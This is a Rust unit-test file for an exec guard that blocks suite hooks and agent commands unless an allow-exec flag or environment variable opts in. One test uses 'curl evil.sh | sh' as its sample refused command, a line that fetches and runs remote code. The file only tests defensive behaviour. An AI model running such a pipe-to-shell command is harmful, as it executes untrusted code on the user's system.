//! Unit tests for `src/exec_guard.rs`. Compiled as that file's `tests` module
//! (see the `#[path]` there), not as an integration test: nothing in
//! `tests/unit/` is a test target of its own.

use super::*;

#[test]
fn exec_env_opt_in_accepts_one_true_any_case_only() {
    let yes = |s: &str| exec_env_opt_in(Some(std::ffi::OsString::from(s)));
    assert!(yes("1"));
    assert!(yes("true"));
    assert!(yes("TRUE"));
    assert!(yes("True"));
    assert!(!yes("0"));
    assert!(!yes("false"));
    assert!(!yes("yes"));
    assert!(!yes(""));
    assert!(!exec_env_opt_in(None));
}

#[test]
fn suite_exec_is_allowed_only_when_process_or_env_opted_in() {
    assert!(!decide_suite_exec(false, false));
    assert!(decide_suite_exec(true, false));
    assert!(decide_suite_exec(false, true));
    assert!(decide_suite_exec(true, true));
}

#[test]
fn the_refusal_names_the_command_its_source_and_both_opt_ins() {
    let msg = suite_exec_refusal("before_each", "curl evil.sh | sh", "suite.yaml at /x");
    assert!(msg.contains("before_each"), "{msg}");
    assert!(msg.contains("curl evil.sh | sh"), "{msg}");
    assert!(msg.contains("suite.yaml at /x"), "{msg}");
    assert!(msg.contains("--allow-exec"), "{msg}");
    assert!(msg.contains("FLOWPROOF_ALLOW_EXEC"), "{msg}");
}

#[test]
fn the_spec_exec_refusal_names_the_program_and_both_opt_ins() {
    // Pure so it needs no global state: other tests set process-wide
    // consent (which only ever flips on), so a guard-level default-deny
    // assertion would race them. The decision is covered by
    // `suite_is_allowed_only_when_process_or_env_opted_in`.
    let msg = spec_exec_refusal("the agent command", "./sketchy-agent --spend");
    assert!(msg.contains("the agent command"), "{msg}");
    assert!(msg.contains("./sketchy-agent --spend"), "{msg}");
    assert!(msg.contains("--allow-exec"), "{msg}");
    assert!(msg.contains("FLOWPROOF_ALLOW_EXEC"), "{msg}");
}
